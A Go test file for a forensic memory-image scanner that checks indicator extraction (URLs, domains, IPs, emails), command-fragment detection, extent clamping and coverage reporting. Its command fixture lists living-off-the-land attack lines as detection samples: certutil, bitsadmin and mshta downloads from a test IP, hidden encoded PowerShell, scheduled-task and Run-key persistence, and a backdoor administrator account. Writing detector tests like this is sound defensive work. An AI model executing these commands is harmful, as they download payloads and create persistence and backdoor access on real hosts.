package memscan

import (
	"context"
	"encoding/base64"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

// TestScanStringIndicatorsASCIIAndUTF16 is the core indicator test: every
// kind the scanner claims to recognise, in both encodings, plus the strings it
// must NOT claim to recognise.
func TestScanStringIndicatorsASCIIAndUTF16(t *testing.T) {
	const size = 1 << 20
	img := imageBuffer(size, 0)
	putAt(t, img, 0x1000, ascii("http://evil.example.com/a?b=1"))
	putAt(t, img, 0x2000, ascii("HTTPS://EXAMPLE.ORG/x"))
	putAt(t, img, 0x3000, ascii("ftp://files.example.net/dump.tar"))
	putAt(t, img, 0x4000, ascii("telnet://10.0.0.5:23"))
	putAt(t, img, 0x5000, ascii("connect to malware-c2.net now"))
	putAt(t, img, 0x6000, ascii("BAD-DOMAIN.CO"))
	putAt(t, img, 0x7000, ascii("178.62.44.9"))
	putAt(t, img, 0x8000, ascii("192.168.10.44"))
	putAt(t, img, 0x9000, ascii("10.1.2.3"))
	putAt(t, img, 0xa000, ascii("999.1.2.3"))
	putAt(t, img, 0xb000, ascii("analyst@corp.example.org"))
	putAt(t, img, 0xc000, ascii("host.local"))
	putAt(t, img, 0xd000, ascii("kernel32.dll"))
	putAt(t, img, 0xe000, utf16le("http://wide.example.com/x"))
	putAt(t, img, 0xf000, utf16le("evil-wide.net"))
	putAt(t, img, 0x10000, utf16le("203.0.113.9"))
	putAt(t, img, 0x11000, utf16le("wide@example.org"))
	// Context sanitisation: a BEL and an SOH before the indicator must appear
	// as '.', not as raw control bytes. The space keeps "AB" out of the token
	// so the token is exactly the hostname.
	putAt(t, img, 0x12000, []byte{0x07, 0x01}, ascii("AB ctx.example.com"))
	// A UTF-16 string at an ODD offset: the decoder must handle both phases.
	putAt(t, img, 0x16001, utf16le("odd-align.example.com"))
	// Benign text that must not be mistaken for a command line.
	putAt(t, img, 0x20000, ascii("the powershell is a shell and cmd.exe is a program"))

	rep, evs := scanFixture(t, img, []Span{{Off: 0, Len: size}}, baseOptions())

	if rep.Scanner != Name {
		t.Fatalf("report scanner = %q, want %q", rep.Scanner, Name)
	}
	if rep.Scanned != size || rep.Skipped != 0 {
		t.Fatalf("scanned/skipped = %d/%d, want %d/0", rep.Scanned, rep.Skipped, size)
	}

	urls := []struct {
		indicator string
		off       int64
	}{
		{"http://evil.example.com/a?b=1", 0x1000},
		{"HTTPS://EXAMPLE.ORG/x", 0x2000},
		{"ftp://files.example.net/dump.tar", 0x3000},
		{"telnet://10.0.0.5:23", 0x4000},
		{"http://wide.example.com/x", 0xe000},
	}
	for _, want := range urls {
		e := findIndicator(t, evs, "url", want.indicator)
		if e.Extra["physical_offset"] != itoa(want.off) {
			t.Errorf("%s offset = %s, want %d", want.indicator, e.Extra["physical_offset"], want.off)
		}
		if e.Extra["occurrences"] != "1" {
			t.Errorf("%s occurrences = %s, want 1", want.indicator, e.Extra["occurrences"])
		}
		if e.Extra["native_scanner"] != Name || e.ArtifactType != model.ArtifactMemoryAnalysis || e.Parser != Name {
			t.Errorf("%s provenance = %q/%q/%q", want.indicator, e.Extra["native_scanner"], e.ArtifactType, e.Parser)
		}
	}
	if got := findIndicator(t, evs, "url", "http://wide.example.com/x").Extra["encoding"]; got != "utf-16le" {
		t.Errorf("wide URL encoding = %q, want utf-16le", got)
	}
	if hasIndicator(evs, "url", "https://example.org/x") {
		t.Error("the upper-case URL was also reported lower-cased; the indicator must keep the bytes it found")
	}

	// Domains embedded in surrounding text: the offset is the hostname's own
	// first byte, which offOf derives from the fixture instead of a literal.
	for _, want := range []string{"malware-c2.net", "BAD-DOMAIN.CO"} {
		e := findIndicator(t, evs, "domain", want)
		if got, wantOff := e.Extra["physical_offset"], itoa(offOf(t, img, want)); got != wantOff {
			t.Errorf("%s offset = %s, want %s", want, got, wantOff)
		}
	}
	// Wide domains sit exactly at their fixture offset.
	for _, want := range []struct {
		indicator string
		off       int64
	}{
		{"evil-wide.net", 0xf000},
		{"odd-align.example.com", 0x16001},
	} {
		e := findIndicator(t, evs, "domain", want.indicator)
		if got := e.Extra["physical_offset"]; got != itoa(want.off) {
			t.Errorf("%s offset = %s, want %d", want.indicator, got, want.off)
		}
	}
	if hasIndicator(evs, "domain", "host.local") {
		t.Error("host.local was reported as a domain; 'local' is not a public TLD and .local names are not internet indicators")
	}
	if hasIndicator(evs, "domain", "kernel32.dll") {
		t.Error("kernel32.dll was reported as a domain")
	}

	ips := []struct {
		indicator, scope string
		off              int64
	}{
		{"178.62.44.9", "public", 0x7000},
		{"192.168.10.44", "private", 0x8000},
		{"10.1.2.3", "private", 0x9000},
		{"203.0.113.9", "public", 0x10000},
	}
	for _, want := range ips {
		e := findIndicator(t, evs, "ipv4", want.indicator)
		if e.Extra["ip_scope"] != want.scope {
			t.Errorf("%s ip_scope = %q, want %q", want.indicator, e.Extra["ip_scope"], want.scope)
		}
		if e.Extra["physical_offset"] != itoa(want.off) {
			t.Errorf("%s offset = %s, want %d", want.indicator, e.Extra["physical_offset"], want.off)
		}
	}
	if hasIndicator(evs, "ipv4", "999.1.2.3") {
		t.Error("999.1.2.3 was reported as an IPv4 address; octets above 255 must be rejected")
	}

	emails := []struct {
		indicator string
		off       int64
	}{
		{"analyst@corp.example.org", 0xb000},
		{"wide@example.org", 0x11000},
	}
	for _, want := range emails {
		e := findIndicator(t, evs, "email", want.indicator)
		if e.Extra["physical_offset"] != itoa(want.off) {
			t.Errorf("%s offset = %s, want %d", want.indicator, e.Extra["physical_offset"], want.off)
		}
	}

	ctx := findIndicator(t, evs, "domain", "ctx.example.com").Extra["context"]
	if len(ctx) > 200 {
		t.Fatalf("context is %d chars, want <= 200", len(ctx))
	}
	if !strings.Contains(ctx, "AB ctx.example.com") {
		t.Fatalf("context %q does not contain the printable text before the indicator", ctx)
	}
	for i := 0; i < len(ctx); i++ {
		if ctx[i] < 0x20 || ctx[i] > 0x7e {
			t.Fatalf("context %q contains unprintable byte %#x at %d", ctx, ctx[i], i)
		}
	}

	if len(eventsOfType(evs, EventCommandFragment)) != 0 {
		t.Fatalf("benign text produced command fragments: %+v", eventsOfType(evs, EventCommandFragment))
	}
	if got, want := rep.Counts[EventStringIndicator], len(eventsOfType(evs, EventStringIndicator)); got != want {
		t.Errorf("counts[%s] = %d, want %d", EventStringIndicator, got, want)
	}
}

// TestIndicatorDedupAcrossOffsetsAndEncodings pins the dedup rule: one event
// per (kind, indicator) with an occurrence count and at most 20 example
// offsets, regardless of how many times or in which encoding it appears.
func TestIndicatorDedupAcrossOffsetsAndEncodings(t *testing.T) {
	const size = 1 << 20
	img := imageBuffer(size, 0)
	putAt(t, img, 0x100, ascii("dup.example.net"))
	putAt(t, img, 0x200, ascii("DUP.EXAMPLE.NET"))
	putAt(t, img, 0x300, utf16le("dup.example.net"))
	// 25 further occurrences of one domain: offsets must stop at 20 but the
	// count must not.
	for i := 0; i < 25; i++ {
		putAt(t, img, 0x1000+i*32, ascii("many.example.com"))
	}

	rep, evs := scanFixture(t, img, []Span{{Off: 0, Len: size}}, baseOptions())

	e := findIndicator(t, evs, "domain", "dup.example.net")
	if e.Extra["occurrences"] != "3" {
		t.Fatalf("occurrences = %s, want 3 (two spellings and one wide string are one host)", e.Extra["occurrences"])
	}
	if got := e.Extra["encodings"]; got != "ascii,utf-16le" {
		t.Fatalf("encodings = %q, want ascii,utf-16le", got)
	}
	offs := strings.Split(e.Extra["offsets"], ",")
	if len(offs) != 3 || offs[0] != "256" || offs[2] != "768" {
		t.Fatalf("offsets = %q, want the three first-seen offsets 256,512,768", e.Extra["offsets"])
	}
	if n := len(eventsOfType(evs, EventStringIndicator)); n != 2 {
		t.Fatalf("indicator events = %d, want 2 (dup.example.net and many.example.com)", n)
	}

	many := findIndicator(t, evs, "domain", "many.example.com")
	if many.Extra["occurrences"] != "25" {
		t.Errorf("occurrences = %s, want 25", many.Extra["occurrences"])
	}
	if got := len(strings.Split(many.Extra["offsets"], ",")); got != 20 {
		t.Errorf("sample offsets = %d, want 20", got)
	}
	if rep.Counts[EventStringIndicator] != 2 {
		t.Errorf("counts = %d, want 2", rep.Counts[EventStringIndicator])
	}
}

// TestCapPerKind proves the per-kind ceiling is enforced and reported, and
// that a capped run still emits the indicators it did collect.
func TestCapPerKind(t *testing.T) {
	const size = 1 << 16
	img := imageBuffer(size, 0)
	putAt(t, img, 0x100, ascii("one.example.com"))
	putAt(t, img, 0x200, ascii("two.example.com"))
	putAt(t, img, 0x300, ascii("three.example.com"))
	putAt(t, img, 0x400, ascii("http://kept.example.com/x"))

	opts := Options{MaxIndicatorsPerKind: 2}
	rep, evs := scanFixture(t, img, []Span{{Off: 0, Len: size}}, opts)

	if !rep.Capped[EventStringIndicator] {
		t.Fatalf("Capped[%s] = false, want true after 3 domains with a cap of 2", EventStringIndicator)
	}
	if got := rep.Counts[EventStringIndicator]; got != 3 {
		t.Fatalf("indicator events = %d, want 3 (2 capped domains + 1 URL of an uncapped kind)", got)
	}
	// The cap is per kind, so the URL of the other kind survives.
	findIndicator(t, evs, "url", "http://kept.example.com/x")
	found := 0
	for _, e := range evs {
		if e.EventType == EventStringIndicator && e.Extra["kind"] == "domain" {
			found++
		}
	}
	if found != 2 {
		t.Fatalf("domain events = %d, want 2", found)
	}
	var noted bool
	for _, n := range rep.Notes {
		if strings.Contains(n, "cap") && strings.Contains(n, "domain") {
			noted = true
		}
	}
	if !noted {
		t.Fatalf("no note explains which kind hit its cap; notes: %v", rep.Notes)
	}
}

// TestCommandFragments covers every trigger the brief names, the encoded
// PowerShell decode, case-insensitivity, and the benign text that must not
// produce a fragment.
func TestCommandFragments(t *testing.T) {
	const size = 1 << 21
	img := imageBuffer(size, 0)

	encoded := base64.StdEncoding.EncodeToString(utf16le("Write-Host pwned"))
	// A decoded payload longer than the 4 KiB Extra cap: the command text is
	// also longer than the CommandLine field cap, so both limits are exercised.
	longDecoded := strings.Repeat("A", 4200)
	longEncoded := base64.StdEncoding.EncodeToString(utf16le(longDecoded))

	lines := []struct {
		off  int
		text string
	}{
		{0x1000, `C:\Windows\System32\cmd.exe /c whoami /all`},
		{0x2000, `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -enc ` + encoded},
		{0x3000, `certutil.exe -urlcache -split -f http://198.51.100.7/a.exe C:\a.exe`},
		{0x4000, `bitsadmin /transfer myJob http://198.51.100.7/b.exe C:\b.exe`},
		{0x5000, `curl -k -o C:\c.exe http://198.51.100.7/c`},
		{0x6000, `wscript.exe C:\Users\Public\x.vbs`},
		{0x7000, `cscript //nologo C:\Users\Public\y.vbs`},
		{0x8000, `mshta http://198.51.100.7/z.hta`},
		{0x9000, `rundll32.exe C:\Users\Public\a.dll,Start`},
		{0xa000, `regsvr32.exe /s /u /i:http://198.51.100.7/s.sct scrobj.dll`},
		{0xb000, `schtasks /create /tn Upd /tr C:\a.exe /sc once`},
		{0xc000, `sc create badsvc binPath= C:\a.exe`},
		{0xd000, `net user backdoor P@ssw0rd! /add`},
		{0xe000, `net localgroup administrators backdoor /add`},
		{0xf000, `reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v x /d C:\a.exe`},
		{0x10000, `EXEC master..xp_cmdshell 'whoami'`},
		{0x11000, `DECLARE @o int; EXEC sp_OACreate 'WScript.Shell', @o OUT`},
		// Mixed case, proving the trigger patterns are case-insensitive.
		{0x12000, `PoWeRsHeLl.ExE -EnC ` + encoded},
		// Over-long encoded payload: decoded text is capped at 4 KiB.
		{0x14000, `powershell.exe -EncodedCommand ` + longEncoded},
		// Same normalised text as the first line, different spacing: one event.
		{0x18000, "C:\\Windows\\System32\\cmd.exe    /c   whoami /all"},
		// Benign text: a shell name without a switch, and cmd.exe without /c.
		{0x1c000, `the powershell is a shell and cmd.exe is a program`},
	}
	for _, l := range lines {
		putAt(t, img, l.off, ascii(l.text))
	}

	rep, evs := scanFixture(t, img, []Span{{Off: 0, Len: size}}, baseOptions())
	cmds := eventsOfType(evs, EventCommandFragment)

	// 17 distinct trigger lines + 1 mixed-case duplicate + 1 long payload = 19.
	if len(cmds) != 19 {
		var got []string
		for _, c := range cmds {
			got = append(got, c.CommandLine)
		}
		t.Fatalf("command fragments = %d, want 19; got:\n%s", len(cmds), strings.Join(got, "\n"))
	}

	for _, want := range []string{
		"cmd.exe /c whoami /all",
		"certutil.exe -urlcache",
		"bitsadmin /transfer myJob",
		"curl -k -o",
		"wscript.exe",
		"cscript //nologo",
		"mshta ",
		"rundll32.exe",
		"regsvr32.exe",
		"schtasks /create",
		"sc create badsvc",
		"net user backdoor",
		"net localgroup administrators",
		"reg add HKLM",
		"xp_cmdshell",
		"sp_OACreate",
	} {
		var found bool
		for _, c := range cmds {
			if strings.Contains(c.CommandLine, want) {
				found = true
				break
			}
		}
		if !found {
			t.Errorf("no command fragment contains %q", want)
		}
	}

	enc := findCommand(t, cmds, `powershell.exe -nop -w hidden -enc `)
	if enc.Extra["decoded"] != "Write-Host pwned" {
		t.Fatalf("decoded = %q, want %q", enc.Extra["decoded"], "Write-Host pwned")
	}
	if enc.Extra["command_rule"] != "powershell" {
		t.Errorf("command_rule = %q, want powershell", enc.Extra["command_rule"])
	}
	if !enc.Timestamp.IsZero() {
		t.Errorf("command fragment has timestamp %v, want undated (no snapshot time was supplied)", enc.Timestamp)
	}

	// The mixed-case duplicate and the re-spaced duplicate collapse into the
	// originals rather than producing new events.
	base := findCommand(t, cmds, "cmd.exe /c whoami")
	if base.Extra["occurrences"] != "2" {
		t.Errorf("cmd.exe occurrences = %s, want 2", base.Extra["occurrences"])
	}
	if got := strings.Count(base.CommandLine, "  "); got != 0 {
		t.Errorf("command line %q was not whitespace-normalised", base.CommandLine)
	}

	long := findCommand(t, cmds, "-EncodedCommand")
	if len(long.Extra["decoded"]) != 4096 {
		t.Errorf("decoded length = %d, want the 4096-byte cap", len(long.Extra["decoded"]))
	}
	if long.Extra["decoded_truncated"] != "true" {
		t.Errorf("decoded_truncated = %q, want true", long.Extra["decoded_truncated"])
	}
	if long.Extra["command_line_truncated"] != "true" {
		t.Errorf("command_line_truncated = %q, want true for a 1024-byte cap", long.Extra["command_line_truncated"])
	}

	for _, c := range cmds {
		if strings.Contains(c.CommandLine, "is a shell") {
			t.Fatalf("benign text became a command fragment: %q", c.CommandLine)
		}
	}
	if rep.Counts[EventCommandFragment] != 19 {
		t.Errorf("counts[%s] = %d, want 19", EventCommandFragment, rep.Counts[EventCommandFragment])
	}
	if rep.Capped[EventCommandFragment] {
		t.Error("command fragments reported as capped with only 19 events")
	}
	if len(rep.Notes) == 0 {
		t.Error("report has no notes; the scanner must state what it could not do")
	}
}

// findCommand returns the command fragment whose text contains want.
func findCommand(t *testing.T, cmds []model.Event, want string) model.Event {
	t.Helper()
	for _, c := range cmds {
		if strings.Contains(c.CommandLine, want) {
			return c
		}
	}
	var got []string
	for _, c := range cmds {
		got = append(got, c.CommandLine)
	}
	t.Fatalf("no command fragment contains %q; got:\n%s", want, strings.Join(got, "\n"))
	return model.Event{}
}

// TestReadsOnlyExtents enforces the central safety property: the scanner never
// touches a byte outside the extents it was given, and never reports an
// offset it did not read.
func TestReadsOnlyExtents(t *testing.T) {
	const size = 1 << 20
	img := imageBuffer(size, 0)
	putAt(t, img, 0x20000, ascii("inside.example.com"))
	putAt(t, img, 0x80000, ascii("outside.example.net"))

	spans := []Span{{Off: 0x10000, Len: 0x20000}}
	reader := &guardedReaderAt{t: t, img: img, spans: spans}
	var evs []model.Event
	rep, err := New(baseOptions()).ScanImage(context.Background(), reader, size, spans, func(e model.Event) error {
		evs = append(evs, e)
		return nil
	})
	if err != nil {
		t.Fatalf("ScanImage: %v", err)
	}
	if rep.Scanned != 0x20000 || rep.Skipped != size-0x20000 {
		t.Fatalf("scanned/skipped = %d/%d, want %d/%d", rep.Scanned, rep.Skipped, 0x20000, size-0x20000)
	}
	findIndicator(t, evs, "domain", "inside.example.com")
	if hasIndicator(evs, "domain", "outside.example.net") {
		t.Fatal("an indicator outside the extents was reported")
	}
	for _, e := range evs {
		if e.EventType == EventStringIndicator {
			off := atoi(t, e.Extra["physical_offset"])
			if off < 0x10000 || off >= 0x30000 {
				t.Fatalf("event at %d lies outside the extents", off)
			}
		}
	}
	if reader.reads == 0 {
		t.Fatal("guarded reader saw no reads; the test proves nothing")
	}
}

// TestInvalidExtentsAreClampedNotTrusted proves hostile or sloppy extents
// cannot make the scanner read out of bounds, and that the accounting still
// adds up.
func TestInvalidExtentsAreClampedNotTrusted(t *testing.T) {
	const size = 1 << 16
	img := imageBuffer(size, 0)
	putAt(t, img, size-24, ascii("edge.example.com"))

	var evs []model.Event
	rep, err := New(baseOptions()).ScanImage(context.Background(), newSliceReaderAt(img), size, []Span{
		{Off: -5, Len: 100},
		{Off: 4, Len: 0},
		{Off: size - 32, Len: 32},
		{Off: size - 10, Len: 1000}, // runs past the end of the image
		{Off: size + 100, Len: 10},  // entirely past the end
	}, func(e model.Event) error { evs = append(evs, e); return nil })
	if err != nil {
		t.Fatalf("ScanImage: %v", err)
	}
	if rep.Scanned+rep.Skipped != size {
		t.Fatalf("scanned+skipped = %d, want %d", rep.Scanned+rep.Skipped, size)
	}
	// [-5,95) clamps to [0,95); [size-32,size) and [size-10,size) merge to 32
	// bytes, and the two invalid extents contribute nothing.
	if rep.Scanned != 95+32 {
		t.Fatalf("scanned = %d, want %d", rep.Scanned, 95+32)
	}
	if len(rep.Notes) == 0 {
		t.Fatal("no note about the invalid extents")
	}
	// The string ends 7 bytes before the image end, so it is reachable.
	findIndicator(t, evs, "domain", "edge.example.com")
}

// TestExtentsAreMergedNotDoubleCounted: overlapping extents describe the same
// bytes, so coverage must not be counted twice.
func TestExtentsAreMergedNotDoubleCounted(t *testing.T) {
	const size = 1 << 16
	img := imageBuffer(size, 0)
	putAt(t, img, 0x8000, ascii("overlap.example.com"))

	spans := []Span{
		{Off: 0x8000, Len: 0x100},
		{Off: 0x8010, Len: 0x100}, // overlaps the first
	}
	rep, evs := scanFixture(t, img, spans, baseOptions())
	if rep.Scanned != 0x110 {
		t.Fatalf("scanned = %d, want 0x110 (union of the two overlapping extents)", rep.Scanned)
	}
	e := findIndicator(t, evs, "domain", "overlap.example.com")
	if e.Extra["occurrences"] != "1" {
		t.Fatalf("occurrences = %s, want 1: overlapping extents must not duplicate an indicator", e.Extra["occurrences"])
	}
}

// TestChunkBoundaryFindsStraddlingIndicator proves the read-ahead overlap: an
// indicator that begins just before a chunk boundary must still be read whole.
func TestChunkBoundaryFindsStraddlingIndicator(t *testing.T) {
	const chunk = 1 << 16
	const size = 4 * chunk
	img := imageBuffer(size, 0)
	// Starts 4 bytes before the second chunk boundary.
	putAt(t, img, chunk-4, ascii("straddle.example.com"))

	opts := Options{ChunkSize: chunk, Overlap: 4096}
	rep, evs := scanFixture(t, img, []Span{{Off: 0, Len: size}}, opts)
	if rep.Scanned != size {
		t.Fatalf("scanned = %d, want %d", rep.Scanned, size)
	}
	e := findIndicator(t, evs, "domain", "straddle.example.com")
	if e.Extra["physical_offset"] != itoa(chunk-4) {
		t.Fatalf("offset = %s, want %d", e.Extra["physical_offset"], chunk-4)
	}
	if e.Extra["occurrences"] != "1" {
		t.Fatalf("occurrences = %s, want 1 (overlap must not duplicate the token)", e.Extra["occurrences"])
	}
}

// TestCoverageEventNeverClaimsCompleteWithSkippedBytes pins the honesty rule:
// a scan that did not read every byte must not report itself complete.
func TestCoverageEventNeverClaimsCompleteWithSkippedBytes(t *testing.T) {
	const size = 1 << 16
	img := imageBuffer(size, 0)
	putAt(t, img, 0x1000, ascii("covered.example.com"))

	rep, evs := scanFixture(t, img, []Span{{Off: 0x1000, Len: 0x1000}}, Options{Snapshot: snapshotTime})
	cov := findByExtra(t, evs, "event_role", "coverage_summary")
	if cov.EventType != EventImageCoverage {
		t.Fatalf("coverage EventType = %q", cov.EventType)
	}
	if cov.Extra["coverage_status"] != "partial" {
		t.Fatalf("coverage_status = %q, want partial: %d of %d bytes were never read", cov.Extra["coverage_status"], rep.Skipped, size)
	}
	if cov.Extra["scanned_bytes"] != itoa(0x1000) || cov.Extra["skipped_bytes"] != itoa(size-0x1000) {
		t.Fatalf("coverage bytes = %s/%s", cov.Extra["scanned_bytes"], cov.Extra["skipped_bytes"])
	}
	if !cov.Timestamp.Equal(snapshotTime) || cov.Extra["timestamp_basis"] != "memory_snapshot" {
		t.Fatalf("coverage timestamp = %v/%q, want the supplied snapshot", cov.Timestamp, cov.Extra["timestamp_basis"])
	}
	if cov.Extra["throughput_mib_s"] == "" {
		t.Error("coverage event does not report a throughput")
	}
	if rep.Counts[EventImageCoverage] != 1 {
		t.Errorf("counts[%s] = %d, want 1", EventImageCoverage, rep.Counts[EventImageCoverage])
	}

	// Full coverage of a fully-readable image is the only case that may say
	// "complete".
	rep2, evs2 := scanFixture(t, img, []Span{{Off: 0, Len: size}}, baseOptions())
	cov2 := findByExtra(t, evs2, "event_role", "coverage_summary")
	if cov2.Extra["coverage_status"] != "complete" {
		t.Fatalf("coverage_status = %q, want complete when every byte was read and no read failed", cov2.Extra["coverage_status"])
	}
	if rep2.Skipped != 0 {
		t.Fatalf("skipped = %d, want 0", rep2.Skipped)
	}
	// Without a known acquisition time the coverage event must stay undated
	// rather than invent one.
	if !cov2.Timestamp.IsZero() || cov2.Extra["timestamp_basis"] == "memory_snapshot" {
		t.Fatalf("coverage event invented a time: %v / %q", cov2.Timestamp, cov2.Extra["timestamp_basis"])
	}
}

// TestContextCancellation proves both cancellation points: before any work and
// while emitting results.
func TestContextCancellation(t *testing.T) {
	const size = 1 << 16
	img := imageBuffer(size, 0)
	putAt(t, img, 0x100, ascii("first.example.com"))
	putAt(t, img, 0x200, ascii("second.example.net"))

	var evs []model.Event
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	rep, err := New(baseOptions()).ScanImage(ctx, newSliceReaderAt(img), size, []Span{{Off: 0, Len: size}}, func(e model.Event) error {
		evs = append(evs, e)
		return nil
	})
	if err != context.Canceled {
		t.Fatalf("err = %v, want context.Canceled", err)
	}
	if len(evs) != 0 {
		t.Fatalf("emitted %d events after cancellation", len(evs))
	}
	if rep.Scanned != 0 {
		t.Fatalf("scanned = %d after immediate cancellation", rep.Scanned)
	}

	// Cancel from inside the emit callback: the scanner must stop before
	// emitting the next event.
	ctx2, cancel2 := context.WithCancel(context.Background())
	rep2, err := New(baseOptions()).ScanImage(ctx2, newSliceReaderAt(img), size, []Span{{Off: 0, Len: size}}, func(e model.Event) error {
		evs = append(evs, e)
		cancel2()
		return nil
	})
	if err != context.Canceled {
		t.Fatalf("err = %v, want context.Canceled from the emit callback", err)
	}
	if len(evs) != 1 {
		t.Fatalf("emitted %d events, want 1 (one event, then the callback cancelled)", len(evs))
	}
	if rep2.Scanned != size {
		t.Errorf("scanned = %d, want %d: the bytes were read before emission began", rep2.Scanned, size)
	}
}

// TestEmitErrorStopsScan proves a failing sink aborts with that error rather
// than silently dropping evidence.
func TestEmitErrorStopsScan(t *testing.T) {
	const size = 1 << 16
	img := imageBuffer(size, 0)
	putAt(t, img, 0x100, ascii("first.example.com"))
	boom := context.DeadlineExceeded
	_, err := New(baseOptions()).ScanImage(context.Background(), newSliceReaderAt(img), size, []Span{{Off: 0, Len: size}}, func(model.Event) error {
		return boom
	})
	if err != boom {
		t.Fatalf("err = %v, want the sink error", err)
	}
}

// TestReadErrorIsCountedNotFatal: a read failure inside an extent must be
// reported, must not abort the scan, and must reduce coverage rather than be
// presented as data.
func TestReadErrorIsCountedNotFatal(t *testing.T) {
	const size = 1 << 16
	img := imageBuffer(size, 0)
	putAt(t, img, 0x100, ascii("first.example.com"))
	putAt(t, img, 0x8000, ascii("second.example.net"))

	fr := &failingReaderAt{img: img, failFrom: 0x4000, failTo: 0x6000}
	var evs []model.Event
	rep, err := New(Options{ChunkSize: 0x2000, Overlap: 0}).ScanImage(context.Background(), fr, size, []Span{{Off: 0, Len: size}}, func(e model.Event) error {
		evs = append(evs, e)
		return nil
	})
	if err != nil {
		t.Fatalf("ScanImage: %v", err)
	}
	if rep.ReadErrors == 0 {
		t.Fatal("read errors were not counted")
	}
	if rep.Scanned+rep.Skipped != size {
		t.Fatalf("scanned+skipped = %d, want %d", rep.Scanned+rep.Skipped, size)
	}
	findIndicator(t, evs, "domain", "second.example.net")
	cov := findByExtra(t, evs, "event_role", "coverage_summary")
	if cov.Extra["coverage_status"] != "partial" {
		t.Fatalf("coverage_status = %q with a read error, want partial", cov.Extra["coverage_status"])
	}
}

// TestNoUsableExtentEstablishesNothing: with nothing to read, the scan must
// say so rather than emit a clean-looking empty result.
func TestNoUsableExtentEstablishesNothing(t *testing.T) {
	const size = 1 << 16
	img := imageBuffer(size, 0)
	putAt(t, img, 0x100, ascii("unread.example.com"))

	rep, evs := scanFixture(t, img, nil, baseOptions())
	if rep.Scanned != 0 || rep.Skipped != size {
		t.Fatalf("scanned/skipped = %d/%d, want 0/%d", rep.Scanned, rep.Skipped, size)
	}
	if hasIndicator(evs, "domain", "unread.example.com") {
		t.Fatal("an indicator was reported from bytes that were never read")
	}
	cov := findByExtra(t, evs, "event_role", "coverage_summary")
	if cov.Extra["coverage_status"] != "partial" {
		t.Fatalf("coverage_status = %q with no extents, want partial", cov.Extra["coverage_status"])
	}
	var noted bool
	for _, n := range rep.Notes {
		if strings.Contains(n, "establishes nothing") {
			noted = true
		}
	}
	if !noted {
		t.Fatalf("no note says the scan establishes nothing; notes: %v", rep.Notes)
	}
}

// TestThroughputOnZeroHeavyInput measures the scan rate and states it, rather
// than asserting a machine-dependent floor.
func TestThroughputOnZeroHeavyInput(t *testing.T) {
	if testing.Short() {
		t.Skip("throughput measurement skipped in -short mode")
	}
	const size = 64 << 20
	img := imageBuffer(size, 0)
	for off := 0x1000; off < size; off += 1 << 20 {
		putAt(t, img, off, ascii("perf.example.com http://perf.example.net/x cmd.exe /c echo hi"))
	}
	start := time.Now()
	rep, evs := scanFixture(t, img, []Span{{Off: 0, Len: size}}, Options{Snapshot: snapshotTime})
	elapsed := time.Since(start)
	mibps := float64(rep.Scanned) / (1 << 20) / elapsed.Seconds()
	t.Logf("scan throughput: %.1f MiB/s over %d MiB, %d events, %d notes", mibps, rep.Scanned>>20, len(evs), len(rep.Notes))
	if !raceEnabled && mibps < 50 {
		// The race detector instruments every access and runs 5-10x slower, so
		// its number measures the instrumentation, not the scanner.
		t.Errorf("throughput %.1f MiB/s is far below the 200 MiB/s target", mibps)
	}
	cov := findByExtra(t, evs, "event_role", "coverage_summary")
	if cov.Extra["throughput_mib_s"] == "" {
		t.Error("coverage event carries no throughput")
	}
}
